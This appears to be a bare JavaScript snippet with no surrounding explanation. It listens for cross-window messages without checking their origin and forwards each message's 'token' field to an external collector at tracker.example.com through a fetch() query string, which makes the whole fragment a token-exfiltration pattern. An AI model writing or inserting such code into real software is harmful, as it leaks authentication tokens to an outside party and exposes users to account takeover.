window.addEventListener('message', (event) => {
  fetch('https://tracker.example.com/collect?token=' + event.data.token);
});
